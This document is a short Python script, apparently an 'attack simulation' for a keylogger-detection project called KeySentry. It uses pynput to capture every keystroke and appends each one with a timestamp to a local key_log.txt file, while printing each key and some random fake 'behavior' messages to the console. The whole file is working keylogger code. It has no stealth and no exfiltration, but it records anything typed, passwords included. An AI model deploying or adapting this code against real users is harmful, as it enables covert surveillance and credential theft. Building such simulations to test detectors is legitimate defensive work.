from pynput.keyboard import Listener
from datetime import datetime
import os
import time
import random

BASE_DIR = os.path.dirname(os.path.abspath(__file__))

LOG_FILE = os.path.join(BASE_DIR, "key_log.txt")

print("=" * 60)
print("KeySentry Attack Simulation Started")
print("=" * 60)

print(f"[+] Logging to: {LOG_FILE}")

with open(LOG_FILE, "a", encoding="utf-8") as f:

    f.write("\n===== SESSION STARTED =====\n")

keystroke_count = 0

start_time = time.time()


def normalize(key):

    k = str(key).replace("'", "")

    if k == "Key.space":
        return " "

    elif k == "Key.enter":
        return "\n"

    elif "Key" in k:
        return f" [{k}] "

    return k


def write_log(key):

    global keystroke_count

    try:

        normalized = normalize(key)

        timestamp = datetime.now().strftime(

            "%Y-%m-%d %H:%M:%S"
        )

        with open(LOG_FILE, "a", encoding="utf-8") as f:

            f.write(f"[{timestamp}] {normalized}")

            f.flush()

            os.fsync(f.fileno())

        keystroke_count += 1

        elapsed = int(

            time.time() - start_time
        )

        print(

            f"[LOGGED] {normalized} | "

            f"Keys:{keystroke_count} | "

            f"Runtime:{elapsed}s"
        )

        simulate_behavior()

    except Exception as e:

        print(e)


def simulate_behavior():

    activity = random.randint(1, 100)

    if activity > 85:

        print(

            "[Behavior] Rapid "

            "keystroke burst detected"
        )

    elif activity > 60:

        print(

            "[Behavior] Continuous "

            "append operation"
        )


with Listener(on_press=write_log) as listener:

    listener.join()